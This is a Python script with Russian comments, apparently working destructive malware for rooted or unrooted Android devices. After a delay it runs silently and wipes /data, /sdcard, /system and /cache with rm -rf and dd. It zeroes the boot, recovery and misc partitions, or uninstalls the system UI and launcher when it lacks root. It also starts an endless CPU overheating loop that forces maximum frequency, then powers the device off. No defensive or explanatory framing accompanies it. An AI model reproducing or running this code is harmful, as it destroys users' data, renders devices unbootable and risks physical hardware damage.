import os
import sys
import time
import json
import subprocess
import threading
import shutil
from pathlib import Path

# Конфигурация (встроенная или из внешнего JSON)
CONFIG = {
    "delay_seconds": 5,
    "use_root": True,
    "destructive_methods": ["erase_data", "overwrite_boot", "thermal_runaway"],
    "target_dirs": ["/data", "/sdcard", "/system", "/cache"],
    "overwrite_pattern": "0xFF"
}

# Если есть файл config.json рядом – загружаем его
if Path("config.json").exists():
    with open("config.json", "r") as f:
        CONFIG.update(json.load(f))

def run_cmd(cmd, use_root=False):
    """Выполняет shell-команду. Если use_root=True и root доступен, использует su -c."""
    if use_root and CONFIG["use_root"]:
        cmd = f"su -c '{cmd}'"
    try:
        result = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=30)
        return result.stdout + result.stderr
    except Exception as e:
        return str(e)

def obtain_root():
    """Проверка root-доступа."""
    try:
        subprocess.run("su -c 'id'", shell=True, check=True, capture_output=True)
        return True
    except:
        return False

def erase_all_data():
    """Удаление всех данных и перезапись."""
    for dir_path in CONFIG["target_dirs"]:
        if os.path.exists(dir_path):
            try:
                if CONFIG["use_root"] and obtain_root():
                    run_cmd(f"rm -rf {dir_path}/*", use_root=True)
                    run_cmd(f"dd if=/dev/urandom of={dir_path} bs=4M count=50", use_root=True)
                else:
                    # Без root – удаляем всё, что доступно
                    shutil.rmtree(dir_path, ignore_errors=True)
            except:
                pass
    # Очистка кэша и синхронизация
    run_cmd("sync", use_root=True)
    run_cmd("echo 3 > /proc/sys/vm/drop_caches", use_root=True)

def overwrite_boot():
    """Перезапись загрузчика и recovery."""
    if obtain_root():
        partitions = ["/dev/block/by-name/boot", "/dev/block/by-name/recovery", "/dev/block/by-name/misc"]
        for part in partitions:
            run_cmd(f"dd if=/dev/zero of={part} bs=1M count=10", use_root=True)
    else:
        # Если root нет – хотя бы удаляем системные приложения
        run_cmd("pm uninstall --user 0 com.android.systemui", use_root=False)
        run_cmd("pm uninstall --user 0 com.android.launcher3", use_root=False)

def thermal_runaway():
    """Бесконечный цикл вычислений для перегрева."""
    def burner():
        a = 0.0
        while True:
            for i in range(100000):
                a += (i ** 0.5) * (i ** 0.333)
            # Попытка повысить частоту CPU
            if obtain_root():
                run_cmd("echo performance > /sys/devices/system/cpu/cpu0/cpufreq/scaling_governor", use_root=True)
                run_cmd("echo 3000000 > /sys/devices/system/cpu/cpu0/cpufreq/scaling_max_freq", use_root=True)
            time.sleep(0.1)
    threading.Thread(target=burner, daemon=True).start()

def destroy():
    """Главная функция разрушения."""
    # Ждём задержку
    time.sleep(CONFIG["delay_seconds"])
    
    # Запускаем методы разрушения параллельно
    threads = []
    for method in CONFIG["destructive_methods"]:
        if method == "erase_data":
            t = threading.Thread(target=erase_all_data)
        elif method == "overwrite_boot":
            t = threading.Thread(target=overwrite_boot)
        elif method == "thermal_runaway":
            t = threading.Thread(target=thermal_runaway)
        else:
            continue
        t.start()
        threads.append(t)
    
    # Ждём завершения (кроме thermal_runaway – бесконечный)
    for t in threads:
        if t.daemon:
            continue
        t.join(timeout=10)
    
    # Финальный удар – выключение
    if obtain_root():
        run_cmd("reboot -p", use_root=True)
    else:
        # Если root нет – завершаем процесс
        os._exit(0)

if __name__ == "__main__":
    # Запуск разрушения (скрыто, без вывода)
    destroy()